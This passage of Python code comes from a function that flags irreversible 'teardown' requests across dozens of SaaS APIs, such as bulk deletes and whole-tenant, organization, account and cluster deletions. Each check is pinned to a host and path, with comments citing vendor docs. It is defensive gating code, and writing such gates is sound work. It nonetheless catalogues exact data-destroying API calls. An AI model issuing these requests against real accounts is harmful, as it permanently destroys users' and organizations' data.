        # (official Vonage docs). DELETE
        # /v1/organization/workspaces/<id>
        # on eu1/us1.platform.bird.com ends
        # access immediately, revokes API
        # keys, and permanently purges data
        # after 7 days (official Bird docs).
        # DELETE /v1/Account/<auth_id>/
        # Application/<app_id>/ on
        # api.plivo.com permanently deletes
        # the application and by default its
        # associated endpoints (official
        # Plivo docs; segment spelling from
        # official plivo-python SDK). Exact
        # terminal and host-pinned, method
        # included. Scoped user, connector,
        # endpoint, and member deletes,
        # reads, and generic-host lookalikes
        # stay allowed.
        if delete and (
                (hostname == "api.nexmo.com"
                 and len(segments) == 3
                 and segments[:2] == ["v2",
                                      "applications"])
                or (hostname in (
                        "eu1.platform.bird.com",
                        "us1.platform.bird.com")
                    and len(segments) == 4
                    and segments[:3] == [
                        "v1", "organization",
                        "workspaces"])
                or (hostname == "api.plivo.com"
                    and len(segments) == 5
                    and segments[0] == "v1"
                    and segments[1] == "Account"
                    and segments[3] == "Application")):
            return True
        # Mollie and Razorpay teardown:
        # DELETE /v2/profiles/<id> on
        # api.mollie.com deletes the
        # payment profile; a deleted
        # profile and its related
        # credentials can no longer be
        # used for accepting payments
        # (official Mollie SDK/docs).
        # DELETE /v2/accounts/<id> on
        # api.razorpay.com deletes /
        # suspends the sub-merchant
        # account (official Razorpay
        # SDK; partner accounts API).
        # Exact terminal and host-pinned,
        # method included. Scoped
        # customer, profile-method,
        # invoice, and account-document
        # deletes, reads, and
        # generic-host lookalikes stay
        # allowed.
        if delete and (
                (hostname == "api.mollie.com"
                 and len(segments) == 3
                 and segments[:2] == ["v2",
                                      "profiles"])
                or (hostname == "api.razorpay.com"
                    and len(segments) == 3
                    and segments[:2] == ["v2",
                                         "accounts"])):
            return True
        # Chatwoot and Miro teardown:
        # DELETE /platform/api/v1/
        # accounts/<id> deletes a whole
        # Chatwoot account (tenant).
        # The Platform API is self-hosted
        # only, so the host varies; the
        # platform path shape is the
        # distinctive part. DELETE
        # /v2/orgs/<org>/teams/<team> on
        # api.miro.com deletes an
        # Enterprise team (official Miro
        # Teams API, organizations:teams:
        # write). Exact terminal, method
        # included. Scoped agent-bot,
        # team, account-user, board, and
        # team-member deletes, reads,
        # creates, and generic-host Miro
        # lookalikes stay allowed.
        if delete and (
                (len(segments) == 5
                 and segments[:4] == [
                     "platform", "api", "v1",
                     "accounts"])
                or (hostname == "api.miro.com"
                    and len(segments) == 5
                    and segments[0] == "v2"
                    and segments[1] == "orgs"
                    and segments[3] == "teams")):
            return True
        # Greenhouse bulk teardown:
        # DELETE /v3/departments/bulk,
        # /v3/offices/bulk, and
        # /v3/notes/bulk on
        # harvest.greenhouse.io queue
        # irreversible deletion of every
        # listed department, office, or
        # candidate note in one request
        # (official Harvest v3 docs;
        # Site Admin, destroy scope).
        # Bulk department delete has no
        # replacement-department option,
        # so jobs and users lose the
        # department outright. Exact
        # terminal, host-pinned, method
        # included. Single department,
        # office, candidate, and note
        # deletes, bulk updates and
        # creates, custom-field-option
        # archiving, reads, and
        # generic-host lookalikes stay
        # allowed. Airtable base and
        # workspace deletes stay allowed
        # too: both land in workspace
        # trash, restorable for 30 days
        # (official Airtable help),
        # matching the Smartsheet and
        # Asana trash precedent.
        if delete and \
                hostname == "harvest.greenhouse.io" \
                and len(segments) == 3 \
                and segments[0] == "v3" \
                and segments[1] in ("departments",
                                    "offices",
                                    "notes") \
                and segments[2] == "bulk":
            return True
        # Intercom bulk teardown:
        # POST /companies/bulk/delete on
        # api.intercom.io (and the EU and
        # AU regional API hosts) permanently
        # deletes up to 1,000 listed
        # companies in one async job; the
        # official docs say it can't be
        # reversed. Exact terminal,
        # host-pinned, method included.
        # Single company and contact
        # deletes, reads, creates, and
        # generic-host lookalikes stay
        # allowed. HubSpot batch archive
        # stays allowed too: archived
        # records can be restored within
        # 90 days (official HubSpot docs),
        # matching the trash precedent.
        if method == "POST" and \
                hostname in ("api.intercom.io",
                             "api.eu.intercom.io",
                             "api.au.intercom.io") \
                and segments == ["companies",
                                 "bulk",
                                 "delete"]:
            return True
        # Kustomer bulk teardown:
        # DELETE /v1/customers/bulk,
        # /v1/conversations/bulk, and
        # /v1/klasses/<name>/bulk on the
        # org host (<org>.api.
        # kustomerapp.com) delete up to
        # 100 listed records per request
        # in one async job; the official
        # help center says deleting
        # customers, conversations, and
        # KObjects is permanent and
        # cannot be undone. Exact
        # terminal, host-pinned to the
        # kustomerapp.com API hosts,
        # method included. Single
        # customer and conversation
        # deletes, bulk creates and
        # updates, merges, reads, and
        # generic-host lookalikes stay
        # allowed.
        if delete and \
                (hostname == "api.kustomerapp.com"
                 or hostname.endswith(
                     ".api.kustomerapp.com")) \
                and ((len(segments) == 3
                      and segments[0] == "v1"
                      and segments[1] in (
                          "customers",
                          "conversations")
                      and segments[2] == "bulk")
                     or (len(segments) == 4
                         and segments[0] == "v1"
                         and segments[1] == "klasses"
                         and segments[3] == "bulk")):
            return True
        # Microsoft Dataverse bulk
        # teardown: POST /api/data/
        # v9.2/BulkDelete submits an
        # async bulk delete job over a
        # query that can span multiple
        # tables, deletes per cascade
        # rules, and does not roll back
        # on failure; with recoverable
        # records off, records are
        # permanently removed and cannot
        # be recovered (official
        # Microsoft Learn docs). POST
        # /api/data/v9.2/DeleteMultiple
        # deletes multiple elastic-table
        # rows immediately in one
        # request. Exact terminal,
        # host-pinned to the org API
        # hosts (<org>.api.crm.
        # dynamics.com, regional
        # <org>.api.crm<N>.dynamics.com,
        # gov <org>.api.crm.
        # microsoftdynamics.us), method
        # included. Single-record
        # deletes, CreateMultiple,
        # UpdateMultiple, UpsertMultiple,
        # reads, and generic-host
        # lookalikes stay allowed.
        # ServiceNow stays allowed too:
        # its Table API delete is
        # single-record only, with no
        # bulk form verified.
        _dv = hostname.split(".")
        if method == "POST" and \
                len(_dv) == 5 and _dv[1] == "api" \
                and ((_dv[3:] == ["dynamics", "com"]
                      and (_dv[2] == "crm"
                           or (_dv[2].startswith("crm")
                               and _dv[2][3:].isdigit())))
                     or _dv[2:] == ["crm",
                                    "microsoftdynamics",
                                    "us"]) \
                and segments[:3] == ["api", "data",
                                     "v9.2"] \
                and len(segments) == 4 \
                and segments[3] in ("BulkDelete",
                                    "DeleteMultiple"):
            return True
        # ImageKit bulk teardown:
        # POST /v1/files/batch/
        # deleteByFileIds on
        # api.imagekit.io permanently
        # deletes up to 100 listed files
        # and all their file versions in
        # one request; there is no trash
        # or restore (official ImageKit
        # API docs). Exact terminal,
        # host-pinned, method included.
        # Single file and file-version
        # deletes, bulk tag edits, copy,
        # move, rename, cache purge,
        # reads, and generic-host
        # lookalikes stay allowed.
        # Filestack and Transloadit stay
        # allowed too: their file and
        # template deletes are
        # single-record only, with no
        # bulk form verified.
        if method == "POST" and \
                hostname == "api.imagekit.io" \
                and segments == ["v1", "files",
                                 "batch",
                                 "deleteByFileIds"]:
            return True
        # Bullhorn bulk teardown:
        # DELETE /rest-services/<corp>/
        # entity/<type>/<id>,<id>,...
        # on rest.bullhornstaffing.com
        # (or a numbered swimlane host,
        # rest<N>.bullhornstaffing.com)
        # hard deletes one or more
        # hard-deletable entities,
        # removing them from the
        # database, and soft deletes
        # the rest (official Bullhorn
        # REST API docs; the comma-
        # separated id list is the
        # documented multi-entity form).
        # Exact terminal, host-pinned,
        # method included, and only the
        # multi-id form gates. Single
        # entity deletes, to-many
        # disassociation, mass updates,
        # reads, and generic-host
        # lookalikes stay allowed.
        # SmartRecruiters and JazzHR
        # stay allowed too:
        # SmartRecruiters candidate
        # delete is single-record only
        # and the JazzHR API has no
        # DELETE method at all, with no
        # bulk form verified for either.
        _bh = hostname.split(".")
        if delete and len(_bh) == 3 \
                and _bh[1:] == ["bullhornstaffing",
                                "com"] \
                and (_bh[0] == "rest"
                     or (_bh[0].startswith("rest")
                         and _bh[0][4:].isdigit())) \
                and len(segments) == 5 \
                and segments[0] == "rest-services" \
                and segments[2] == "entity" \
                and re.fullmatch(
                    r"\d+(,\d+)+", segments[4]):
            return True
        # Rippling bulk teardown:
        # POST /custom-objects/<api_name>/
        # records/bulk-delete/ on
        # rest.ripplingapis.com bulk
        # deletes listed custom-object
        # records in one request, and
        # DELETE /custom-objects/<api_name>/
        # deletes the custom object
        # itself, the model and database
        # holding its records (official
        # Rippling developer docs).
        # Exact terminal, host-pinned,
        # method included. Single record,
        # field, and category deletes,
        # bulk create/update, reads, and
        # generic-host lookalikes stay
        # allowed. Deputy, Homebase, and
        # Acuity stay allowed too: no
        # official bulk-delete form
        # verified for any of them
        # (Homebase public API is
        # read-only, Acuity deletes are
        # single-record).
        if hostname == "rest.ripplingapis.com" and (
                (method == "POST"
                 and len(segments) == 4
                 and segments[0] == "custom-objects"
                 and segments[2:] == ["records",
                                      "bulk-delete"])
                or (delete
                    and len(segments) == 2
                    and segments[0] == "custom-objects")):
            return True
        # Deel org-structure teardown:
        # DELETE /rest/hris/
        # organization_structures/<id>
        # and the /external/<external_id>
        # form (plus /rest/v2 equivalents)
        # on api.letsdeel.com delete a
        # whole HRIS org structure, the
        # hierarchy holding its teams
        # (official Deel developer docs).
        # Exact terminal, host-pinned,
        # method included. PATCH org
        # structure, legal-entity archive,
        # single-record deletes, bulk
        # creates/updates, reads, and
        # generic-host lookalikes stay
        # allowed. Workday and Doodle
        # stay allowed too: no official
        # bulk-delete form verified for
        # either (Workday Extend bulk
        # delete is third-party documented
        # only, Doodle public API is
        # deprecated).
        if delete and hostname == "api.letsdeel.com" and (
                (len(segments) == 4
                 and segments[:3] == ["rest", "hris",
                                      "organization_structures"])
                or (len(segments) == 5
                    and segments[:4] == ["rest", "hris",
                                         "organization_structures",
                                         "external"])
                or (len(segments) == 5
                    and segments[:4] == ["rest", "v2", "hris",
                                         "organization_structures"])
                or (len(segments) == 6
                    and segments[:5] == ["rest", "v2", "hris",
                                         "organization_structures",
                                         "external"])):
            return True
        # NetSuite batch teardown: DELETE
        # /services/rest/record/v1/<recordType>
        # ?ids=1,2 on <account>.suitetalk.api.
        # netsuite.com deletes up to 100 listed
        # records of one type in one async batch
        # request (official Oracle NetSuite
        # deleteList docs). Gates only with 2+
        # ids in the ids parameter (internal or
        # eid: external forms, comma may be
        # percent-encoded). Exact terminal,
        # account-host-pinned, method included.
        # Single-record deletes, a single-id
        # batch, batch reads/creates/updates,
        # and generic-host or suffix-lookalike
        # hosts stay allowed. SAP core and the
        # SuccessFactors/Ariba/Concur suites stay
        # allowed too: OData single-entity
        # deletes on tenant hosts, mass deletion
        # is body-dependent, no host pin.
        _ns_ids = re.search(r"(?:^|&)ids=([^&]*)", query)
        if delete and _ns_ids \
                and re.fullmatch(
                    r"[a-z0-9][a-z0-9_-]*"
                    r"\.suitetalk\.api\.netsuite\.com",
                    hostname) \
                and len(segments) == 5 \
                and segments[:4] == ["services", "rest",
                                     "record", "v1"] \
                and len([part for part in re.sub(
                    r"%2c", ",", _ns_ids.group(1),
                    flags=re.I).split(",")
                    if part.strip(" '\"")]) >= 2:
            return True
        # Sinch / Infobip bulk teardown: Sinch
        # DELETE /v1/projects/<id>/contacts:
        # deleteAll on <region>.conversation.
        # api.sinch.com deletes all contacts
        # under a project plus associated
        # conversations and messages, and
        # DELETE /v1/projects/<id>/contacts on
        # <region>.conversationbatch.api.
        # sinch.com deletes a batch of up to
        # 1000 contacts (official Sinch
        # developer docs; region us/eu/br).
        # Infobip DELETE /people/2/persons/
        # batch and /people/2/companies/batch
        # on <subdomain>.api.infobip.com
        # batch-delete up to 1000 persons or
        # companies (official Infobip docs).
        # Exact terminal, host-pinned, method
        # included. Single-contact/person/
        # company deletes, batch creates and
        # updates, reads, merge, removing
        # persons from a company (unlink
        # only), and generic-host or suffix-
        # lookalike hosts stay allowed.
        if delete and (
                (re.fullmatch(
                    r"(?:us|eu|br)\.conversation"
                    r"\.api\.sinch\.com", hostname)
                 and len(segments) == 4
                 and segments[:2] == ["v1", "projects"]
                 and segments[3].lower() in (
                     "contacts:deleteall",
                     "contacts%3adeleteall"))
                or (re.fullmatch(
                    r"(?:us|eu|br)\.conversationbatch"
                    r"\.api\.sinch\.com", hostname)
                    and len(segments) == 4
                    and segments[:2] == ["v1", "projects"]
                    and segments[3] == "contacts")
                or (re.fullmatch(
                    r"[a-z0-9][a-z0-9_-]*"
                    r"\.api\.infobip\.com", hostname)
                    and len(segments) == 4
                    and segments[:2] == ["people", "2"]
                    and segments[2] in ("persons",
                                        "companies")
                    and segments[3] == "batch")):
            return True
        # Zoom / Wistia teardown: Zoom
        # DELETE /v2/users/<id>?action=delete
        # on api.zoom.us permanently deletes
        # the user and, absent transfer
        # params, their meetings, webinars,
        # and cloud recordings (official Zoom
        # developer docs; the default action
        # is disassociate, unlink only).
        # Wistia DELETE /modern/folders/<id>
        # on api.wistia.com deletes a folder
        # and the media inside it, DELETE
        # .../subfolders/bulk_delete deletes
        # many subfolders with their media
        # soft-deleted, and POST /modern/bulk
        # with a delete operation batch-
        # deletes up to 1000 records (official
        # Wistia docs). Exact terminal,
        # host-pinned, method included.
        # Disassociate, single meeting,
        # recording, media, and subfolder
        # deletes, bulk non-delete
        # operations, reads, and generic-host
        # or suffix-lookalike hosts stay
        # allowed.
        if ((delete
                and hostname == "api.zoom.us"
                and len(segments) == 3
                and segments[:2] == ["v2", "users"]
                and "action=delete" in
                query.lower().split("&"))
            or (hostname == "api.wistia.com"
                and ((delete
                      and len(segments) == 3
                      and segments[:2] ==
                      ["modern", "folders"])
                     or (delete
                         and len(segments) == 5
                         and segments[:2] ==
                         ["modern", "folders"]
                         and segments[3:] ==
                         ["subfolders",
                          "bulk_delete"])
                     or (method == "POST"
                         and segments ==
                         ["modern", "bulk"]
                         and re.search(
                             r'\\?"operation\\?"'
                             r'\s*:\s*\\?"delete\\?"',
                             stage))))):
            return True
        # GitBook / ReadMe docs teardown:
        # GitBook DELETE /v1/spaces/<id> on
        # api.gitbook.com deletes a whole docs
        # space, restorable from trash only
        # within 7 days (official GitBook
        # docs). ReadMe DELETE
        # /v2/branches/<branch> on
        # api.readme.com deletes a whole
        # version/branch with its guides,
        # recipes, and reference, restorable
        # only 7 days, and the legacy DELETE
        # /api/v1/version/<version> on
        # dash.readme.com and dash.readme.io
        # (both shown in official ReadMe docs)
        # deletes a whole version. Exact
        # terminal, host-pinned, method
        # included. Collection, site, and
        # site-space deletes, restore, single
        # page, category, spec, and changelog
        # deletes, branch creates and merges,
        # reads, and generic-host or suffix-
        # lookalike hosts stay allowed.
        if delete and (
                (hostname == "api.gitbook.com"
                 and len(segments) == 3
                 and segments[:2] == ["v1", "spaces"])
                or (hostname == "api.readme.com"
                    and len(segments) == 3
                    and segments[:2] ==
                    ["v2", "branches"])
                or (hostname in ("dash.readme.com",
                                 "dash.readme.io")
                    and len(segments) == 4
                    and segments[:3] ==
                    ["api", "v1", "version"])):
            return True
        # Stream Chat teardown: POST
        # /channels/delete on
        # chat.stream-io-api.com bulk-deletes
        # up to 100 channels and optionally
        # all of their messages, async, and
        # soft or hard deleted messages
        # cannot be recovered (official
        # Stream docs). POST /users/delete
        # batch-deletes users; the default
        # is a restorable soft delete, so it
        # gates only when the body carries a
        # hard or pruning mode for user,
        # messages, or conversations, which
        # permanently deletes the user, their
        # messages, or their conversation
        # channels. POST
        # /channels/<type>/<id>/truncate
        # gates only with hard_delete true,
        # which permanently deletes every
        # message in the channel; a plain
        # truncate only hides history. The
        # api/v2 prefixed forms are the same
        # endpoints. Exact terminal,
        # host-pinned, method included.
        # Single channel, message, and device
        # deletes, soft user deletes, user
        # export and upsert, channel query
        # and update, reads, and generic-host
        # or suffix-lookalike hosts stay
        # allowed.
        if method == "POST" \
                and hostname == \
                "chat.stream-io-api.com":
            rest = segments[2:] if \
                segments[:2] == ["api", "v2"] \
                else segments
            if rest == ["channels", "delete"]:
                return True
            if rest == ["users", "delete"] \
                    and re.search(
                        r'\\?"(?:user|messages|'
                        r'conversations)\\?"'
                        r'\s*:\s*\\?"'
                        r'(?:hard|pruning)\\?"',
                        stage):
                return True
            if len(rest) == 4 \
                    and rest[0] == "channels" \
                    and rest[3] == "truncate" \
                    and re.search(
                        r'\\?"hard_delete\\?"'
                        r'\s*:\s*true',
                        stage):
                return True
        # Liveblocks teardown: DELETE
        # /v2/rooms/<id> on api.liveblocks.io
        # deletes a whole room, which is no
        # longer accessible from the API or
        # dashboard and cannot be restored,
        # and DELETE /v2/rooms/<id>/storage
        # deletes all of the room's Storage
        # data and disconnects its users
        # (official Liveblocks REST docs).
        # Exact terminal, host-pinned, method
        # included. Single thread, comment,
        # version, schema, group, and
        # notification deletes, room creates
        # and updates, broadcast, reads, and
        # generic-host or suffix-lookalike
        # hosts stay allowed.
        if delete \
                and hostname == "api.liveblocks.io" \
                and segments[:2] == ["v2", "rooms"] \
                and (len(segments) == 3
                     or (len(segments) == 4
                         and segments[3] == "storage")):
            return True
        # Ably / Daily realtime teardown:
        # Ably DELETE /v1/apps/<id> on
        # control.ably.net deletes the whole
        # application with its channels, keys,
        # rules, queues, and namespaces, no
        # undelete (official Ably Control API
        # OpenAPI). Daily DELETE
        # /v1/batch/rooms on api.daily.co
        # batch-deletes up to 1000 rooms per
        # request (official Daily REST docs).
        # Exact terminal, host-pinned, method
        # included. Ably namespace, queue,
        # rule, and key deletes, app creates,
        # updates, and lists, Daily
        # single-room delete (the name can be
        # recreated), room creates, updates,
        # and presence, batch room create,
        # recording and transcript single
        # deletes, reads, and generic-host or
        # suffix-lookalike hosts stay allowed.
        if delete and (
                (hostname == "control.ably.net"
                 and len(segments) == 3
                 and segments[:2] == ["v1", "apps"])
                or (hostname == "api.daily.co"
                    and segments ==
                    ["v1", "batch", "rooms"])):
            return True
        # Sendbird / CometChat / TalkJS chat
        # teardown: Sendbird DELETE
        # /v3/group_channels/<url> and
        # /v3/open_channels/<url> on
        # api-<app>.sendbird.com delete the
        # whole channel with its messages
        # (official Sendbird Chat Platform
        # API docs). CometChat DELETE
        # /v3/groups/<guid> on
        # <app>.api-<region>.cometchat.io
        # permanently deletes the group, and
        # DELETE /v3/users/<uid> gates only
        # with permanent true in the body,
        # which irreversibly deletes the user
        # with all messages and conversations;
        # the default is a recoverable
        # deactivation (official CometChat
        # REST docs). TalkJS DELETE
        # /v1/<app>/conversations/<id> on
        # api.talkjs.com deletes the whole
        # conversation (official TalkJS REST
        # docs). Exact terminal, host-pinned,
        # method included. Single message,
        # metadata, member, participant, and
        # role deletes, channel unhide, user
        # deactivation, creates, updates,
        # reads, and generic-host or
        # suffix-lookalike hosts stay allowed.
        if delete and (
                (len(labels) == 3
                 and labels[0].startswith("api-")
                 and labels[1:] == ["sendbird", "com"]
                 and len(segments) == 3
                 and segments[0] == "v3"
                 and segments[1] in
                 ("group_channels", "open_channels"))
                or (len(labels) == 4
                    and labels[1].startswith("api-")
                    and labels[2:] ==
                    ["cometchat", "io"]
                    and len(segments) == 3
                    and segments[0] == "v3"
                    and (segments[1] == "groups"
                         or (segments[1] == "users"
                             and re.search(
                                 r'\\?"permanent\\?"'
                                 r'\s*:\s*true',
                                 stage))))
                or (hostname == "api.talkjs.com"
                    and len(segments) == 4
                    and segments[0] == "v1"
                    and segments[2] ==
                    "conversations")):
            return True
        # Zuora / Maxio billing teardown:
        # Zuora DELETE /v1/accounts/<key> and
        # the CRUD spelling DELETE
        # /v1/object/account/<id> on the
        # rest*.zuora.com data-center hosts
        # delete a whole customer billing
        # account (official Zuora v1 API and
        # data-center docs). Maxio Advanced
        # Billing DELETE /customers/<id>.json
        # on <site>.chargify.com (or
        # <site>.ebilling.maxio.com)
        # permanently deletes the customer
        # record, which cannot be reversed
        # (official Maxio docs). Exact
        # terminal, host-pinned, method
        # included. Subscription cancel (a
        # reversible state change, not a
        # delete), single contact, invoice,
        # payment, and payment-profile
        # deletes, creates, updates, reads,
        # and generic-host or
        # suffix-lookalike hosts stay allowed.
        if delete and (
                (labels[0] == "rest"
                 and labels[-2:] == ["zuora", "com"]
                 and ((len(segments) == 3
                       and segments[:2] ==
                       ["v1", "accounts"])
                      or (len(segments) == 4
                          and segments[:3] ==
                          ["v1", "object",
                           "account"])))
                or ((labels[-2:] ==
                     ["chargify", "com"]
                     or labels[-3:] ==
                     ["ebilling", "maxio", "com"])
                    and len(segments) == 2
                    and segments[0] == "customers"
                    and segments[1].endswith(
                        ".json"))):
            return True
        # Recurly billing teardown: DELETE
        # /accounts/<id> on v3.recurly.com
        # deactivates the account, which
        # permanently deletes its stored
        # billing information and cancels
        # every active subscription, and
        # the v2 spelling DELETE
        # /v2/accounts/<code> on a
        # <site>.recurly.com host closes it
        # the same way (official Recurly
        # docs). Exact terminal,
        # host-pinned, method included.
        # Single subscription terminate,
        # billing-info and external-account
        # deletes, creates, updates, reads,
        # and generic-host or
        # suffix-lookalike hosts stay
        # allowed. Chargebee customer and
        # subscription delete already gate
        # below; Paddle has no customer
        # delete (archive is reversible).
        if delete and (
                (hostname == "v3.recurly.com"
                 and len(segments) == 2
                 and segments[0] == "accounts")
                or (labels[-2:] ==
                    ["recurly", "com"]
                    and len(labels) >= 3
                    and len(segments) == 3
                    and segments[:2] ==
                    ["v2", "accounts"])):
            return True
        # Clerk identity teardown: DELETE
        # /v1/organizations/<id> on
        # api.clerk.com deletes the whole
        # organization (memberships,
        # invitations, domains), and the
        # Platform API spelling DELETE
        # /v1/platform/applications/<id>
        # permanently deletes the
        # application and all its
        # instances, dev and production
        # user pools included (official
        # Clerk docs). Exact terminal,
        # host-pinned, method included.
        # Membership, single-user, logo,
        # favicon, domain, and OAuth
        # application deletes, creates,
        # updates, reads, and generic-host
        # or suffix-lookalike hosts stay
        # allowed. FastSpring, Polar,
        # Creem, and Dodo checked this run
        # and closed no-gate: no API
        # account/store/organization
        # delete exists (dashboard or
        # support only, scoped deletes).
        if delete and hostname == "api.clerk.com" and (
                (len(segments) == 3
                 and segments[:2] ==
                 ["v1", "organizations"])
                or (len(segments) == 4
                    and segments[:3] ==
                    ["v1", "platform",
                     "applications"])):
            return True
        # Kinde / PropelAuth identity teardown:
        # Kinde's Management API base is the
        # tenant domain <business>.kinde.com.
        # DELETE /api/v1/organization/<code>
        # (singular) permanently deletes the
        # organization, removes all its users,
        # and deletes its settings, feature
        # flags, and data, irreversibly, and
        # DELETE /api/v1/applications/<id>
        # (plural) permanently deletes the
        # client application with its auth,
        # token, and session settings and API
        # links (official Kinde docs).
        # PropelAuth's backend API base is the
        # environment Auth URL, by default
        # <env>.propelauth.com, and DELETE
        # /api/backend/v1/org/<id> deletes the
        # whole organization (official
        # PropelAuth docs). Exact terminal,
        # tenant-host-pinned, method included.
        # Org invite/member/role/permission
        # deletes, application connection and
        # access-role removal, single-user
        # deletes, remove_user/change_role
        # forms, pending-invite deletes,
        # creates, updates, reads, and
        # generic-host or suffix-lookalike
        # hosts stay allowed. Privy checked
        # and closed no-gate: its API deletes
        # single users only, and app deletion
        # is undocumented dashboard-only.
        if delete and (
                (labels[-2:] == ["kinde", "com"]
                 and len(labels) >= 3
                 and len(segments) == 4
                 and segments[:3] ==
                 ["api", "v1", "organization"])
                or (labels[-2:] == ["kinde", "com"]
                    and len(labels) >= 3
                    and len(segments) == 4
                    and segments[:3] ==
                    ["api", "v1", "applications"])
                or (labels[-2:] ==
                    ["propelauth", "com"]
                    and len(labels) >= 3
                    and len(segments) == 5
                    and segments[:4] ==
                    ["api", "backend", "v1",
                     "org"])):
            return True
        # Logto identity teardown: the Logto
        # Cloud API base is cloud.logto.io,
        # and DELETE /api/tenants/<id>
        # deletes the whole tenant (official
        # Logto docs). A tenant's Management
        # API base is <tenant-id>.logto.app,
        # where DELETE /api/applications/<id>
        # deletes the application and DELETE
        # /api/organizations/<id> deletes the
        # organization (official Logto docs).
        # Exact terminal, host-pinned, method
        # included. Organization member and
        # application removal, application
        # role and secret deletes, single-user
        # deletes, creates, updates, reads,
        # and generic-host or suffix-lookalike
        # hosts stay allowed.
        if delete and (
                (hostname == "cloud.logto.io"
                 and len(segments) == 3
                 and segments[:2] ==
                 ["api", "tenants"])
                or (labels[-2:] == ["logto", "app"]
                    and len(labels) >= 3
                    and len(segments) == 3
                    and segments[:2] in
                    (["api", "applications"],
                     ["api", "organizations"]))):
            return True
        # Hanko and Zitadel identity teardown:
        # Hanko Cloud's Admin API base is
        # <tenant>.hanko.io/admin, and DELETE
        # /admin/organizations/<id> deletes the
        # organization, cascading to its
        # memberships and role bindings
        # (official Hanko docs). Zitadel Cloud
        # hosts are <instance>.zitadel.cloud;
        # DELETE /v2/organizations/<id> and the
        # legacy DELETE /management/v1/orgs/me
        # delete the organization and all its
        # resources, users, projects, and
        # grants (official Zitadel docs and
        # proto), as does the Connect RPC form
        # POST /zitadel.org.v2.OrganizationService/
        # DeleteOrganization. Exact terminal,
        # host-pinned, method included. Member,
        # role, metadata, domain, and
        # single-user deletes, creates, updates,
        # reads, and generic-host or
        # suffix-lookalike hosts stay allowed.
        if delete and (
                (labels[-2:] == ["hanko", "io"]
                 and len(labels) >= 3
                 and len(segments) == 3
                 and segments[:2] ==
                 ["admin", "organizations"])
                or (labels[-2:] ==
                    ["zitadel", "cloud"]
                    and len(labels) >= 3
                    and ((len(segments) == 3
                          and segments[:2] ==
                          ["v2", "organizations"])
                         or segments ==
                         ["management", "v1",
                          "orgs", "me"]))):
            return True
        if method == "POST" \
                and labels[-2:] == ["zitadel", "cloud"] \
                and len(labels) >= 3 \
                and segments == [
                    "zitadel.org.v2.OrganizationService",
                    "DeleteOrganization"]:
            return True
        # ActiveCampaign bulk teardown: account API
        # hosts are <account>.api-us1.com,
        # <account>.api-eu1.com, and the legacy
        # <account>.activehosted.com (official
        # ActiveCampaign docs). DELETE
        # /api/3/contacts/bulk_delete deletes many
        # contacts in one call, with a deleteAll
        # shape that wipes every subscribed contact;
        # /api/3/accounts/bulk_delete,
        # /api/3/campaigns/bulk_delete, and
        # /api/3/messages/bulk_delete delete many
        # accounts, campaigns, and messages at once;
        # /api/3/group/bulk_delete deletes user
        # groups (POST accepted with the same
        # parameters); DELETE /api/3/lists/<id>
        # deletes a whole mailing list, and DELETE
        # /api/3/dealGroups/<id> deletes a pipeline
        # with all its stages and deals. Exact
        # terminal, host-pinned, method included.
        # Single contact, account, campaign, message,
        # and tag deletes, personalization-variable
        # bulk delete, creates, updates, reads, and
        # generic-host or suffix-lookalike hosts
        # stay allowed.
        ac_host = len(labels) >= 3 and labels[-2:] in (
            ["api-us1", "com"], ["api-eu1", "com"],
            ["activehosted", "com"])
        if ac_host and delete and len(segments) == 4 \
                and segments[:2] == ["api", "3"] \
                and (segments[2:] in (
                    ["contacts", "bulk_delete"],
                    ["accounts", "bulk_delete"],
                    ["campaigns", "bulk_delete"],
                    ["messages", "bulk_delete"],
                    ["group", "bulk_delete"])
                     or segments[2] in
                     ("lists", "dealGroups")):
            return True
        if ac_host and method == "POST" \
                and segments == ["api", "3", "group",
                                 "bulk_delete"]:
            return True
        # Brevo and MailerLite list teardown: Brevo
        # DELETE api.brevo.com/v3/contacts/folders/<id>
        # permanently deletes the folder and all contact
        # lists in it, and DELETE /v3/contacts/lists/<id>
        # permanently deletes a whole contact list
        # (contacts survive, official Brevo docs).
        # MailerLite DELETE
        # connect.mailerlite.com/api/groups/<id> deletes
        # a whole subscriber group, its static list
        # (subscribers survive, official MailerLite
        # docs). Exact terminal, host-pinned, method
        # included. Single contact and subscriber
        # deletes, attribute, segment, and campaign
        # deletes, creates, updates, reads, and
        # generic-host or suffix-lookalike hosts stay
        # allowed. Hotjar closed no-gate this run: its
        # API is survey export plus single-user data
        # deletion only, no site or organization delete.
        if delete and hostname == "api.brevo.com" \
                and len(segments) == 4 \
                and segments[:2] == ["v3", "contacts"] \
                and segments[2] in ("folders", "lists"):
            return True
        if delete and hostname == "connect.mailerlite.com" \
                and len(segments) == 3 \
                and segments[:2] == ["api", "groups"]:
            return True
        # FusionAuth (self-hosted, arbitrary host):
        # DELETE /api/tenant/<id> permanently deletes
        # the tenant plus all its users, applications,
        # and groups (?async=true only defers it), and
        # DELETE /api/application/<id>?hardDelete=true
        # permanently removes the application. Exact
        # terminal, host-agnostic: any /api/tenant/<id>
        # DELETE is a tenant teardown. The soft
        # application delete (reversible deactivation),
        # single user/group/key deletes, creates, and
        # reads stay allowed.
        if delete and len(segments) == 3 \
                and segments[:2] == ["api", "tenant"]:
            return True
        if delete and len(segments) == 3 \
                and segments[:2] == ["api", "application"] \
                and re.search(r"(?:^|&)hardDelete=true(?:&|$)",
                              query):
            return True
        # SuperTokens core (self-hosted, arbitrary
        # host): POST /recipe/multitenancy/app/remove
        # irreversibly deletes the app, all its
        # tenants, and all associated user data, and
        # POST .../multitenancy/tenant/remove (with or
        # without the appid-<app> prefix) deletes a
        # whole tenant. Distinctive path shape, exact
        # terminal. User-tenant disassociation,
        # third-party config removes, single user
        # deletes, creates, and reads stay allowed.
        if method == "POST" and (
                segments == ["recipe", "multitenancy",
                             "app", "remove"]
                or segments == ["recipe", "multitenancy",
                                "tenant", "remove"]
                or (len(segments) == 5
                    and segments[0].startswith("appid-")
                    and segments[1:] == ["recipe",
                                         "multitenancy",
                                         "tenant",
                                         "remove"])):
            return True
        # CockroachDB Cloud: DELETE /api/v1/clusters/<id>
        # deletes the cluster and all of its data, and
        # deleted clusters cannot be restored. Exact
        # terminal on cockroachlabs.cloud only; single
        # database/user/backup deletes, creates, scaling,
        # and reads stay allowed. The ccloud cluster
        # delete CLI form gates in the CLI table.
        if delete and hostname == "cockroachlabs.cloud" \
                and len(segments) == 4 \
                and segments[:3] == ["api", "v1", "clusters"]:
            return True
        # Weaviate: DELETE /v1/schema/<class> drops the class
        # and every object in it. The singular schema path
        # with an uppercase class name (Weaviate class names
        # always start uppercase) is distinctive enough on
        # any host, including a proxied self-hosted one;
